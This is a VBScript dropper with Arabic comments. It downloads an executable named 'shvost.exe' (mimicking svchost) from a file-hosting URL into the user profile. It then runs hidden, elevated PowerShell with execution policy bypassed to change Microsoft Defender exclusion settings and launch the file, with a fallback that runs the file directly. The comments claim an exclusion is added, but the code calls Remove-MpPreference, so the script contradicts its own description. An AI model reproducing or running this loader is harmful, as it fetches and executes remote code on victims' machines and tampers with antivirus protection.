Set WshShell = CreateObject("WScript.Shell")
UserProfile = WshShell.ExpandEnvironmentStrings("%USERPROFILE%")

FileURL = "https://cold-eu-agl-1.gofile.io/download/web/d91a7f5c-ab83-4063-8d11-f802e7cdb4f7/shvost.exe"
FileName = "shvost.exe"
SavePath = UserProfile & "\" & FileName

On Error Resume Next
Set HTTP = CreateObject("MSXML2.ServerXMLHTTP.6.0")
HTTP.SetOption 2, 13056 ' SSL
HTTP.Open "GET", FileURL, False
HTTP.Send

If HTTP.Status = 200 Or HTTP.Status = 302 Then
    Set Stream = CreateObject("ADODB.Stream")
    Stream.Type = 1
    Stream.Open
    Stream.Write HTTP.ResponseBody
    Stream.SaveToFile SavePath, 2 ' 2 يعني overwrite إذا وجد
    Stream.Close
    Set Stream = Nothing
Else
    MsgBox "فشل التنزيل. كود الخطأ: " & HTTP.Status, 16, "تنبيه"
    WScript.Quit
End If
Set HTTP = Nothing
On Error Goto 0

' التحقق من وجود الملف
Set fso = CreateObject("Scripting.FileSystemObject")
If fso.FileExists(SavePath) Then
    ' نحاول تشغيل الملف مباشرة أولاً
    ' إذا أردت إضافة استثناء، يجب تنفيذ أمر PowerShell بشكل منفصل وبصيغة صحيحة
    
    Dim psCommand
    ' أمر PowerShell لإضافة الاستثناء ثم تشغيل الملف
    ' نستخدم تنسيقًا آمنًا لعلامات الاقتباس
    psCommand = "Remove-MpPreference -ExclusionPath '" & UserProfile & "' -Force; Start-Process '" & SavePath & "'"
    
    ' تشغيل PowerShell كمسؤول (runas)
    ' ملاحظة: قد يطلب UAC موافقة المستخدم
    CreateObject("Shell.Application").ShellExecute "powershell.exe", _
        "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command """ & psCommand & """", _
        "", "runas", 0
        
    ' انتظار بسيط للتأكد من بدء العملية (اختياري)
    WScript.Sleep 2000
    
    ' تحقق إضافي: إذا لم يفتح، حاول تشغيله مباشرة بدون PowerShell
    If Not IsProcessRunning(FileName) Then
        WshShell.Run """" & SavePath & """", 1, False
    End If
Else
    MsgBox "تم التنزيل ولكن الملف غير موجود في المسار المتوقع.", 48, "تحذير"
End If

Set fso = Nothing
Set WshShell = Nothing

' دالة مساعدة للتحقق من تشغيل العملية (اختيارية)
Function IsProcessRunning(procName)
    Dim objWMIService, colProcesses, objProcess
    Set objWMIService = GetObject("winmgmts:{impersonationLevel=impersonate}!\\.\root\cimv2")
    Set colProcesses = objWMIService.ExecQuery("Select * from Win32_Process Where Name = '" & procName & "'")
    If colProcesses.Count > 0 Then
        IsProcessRunning = True
    Else
        IsProcessRunning = False
    End If
End Function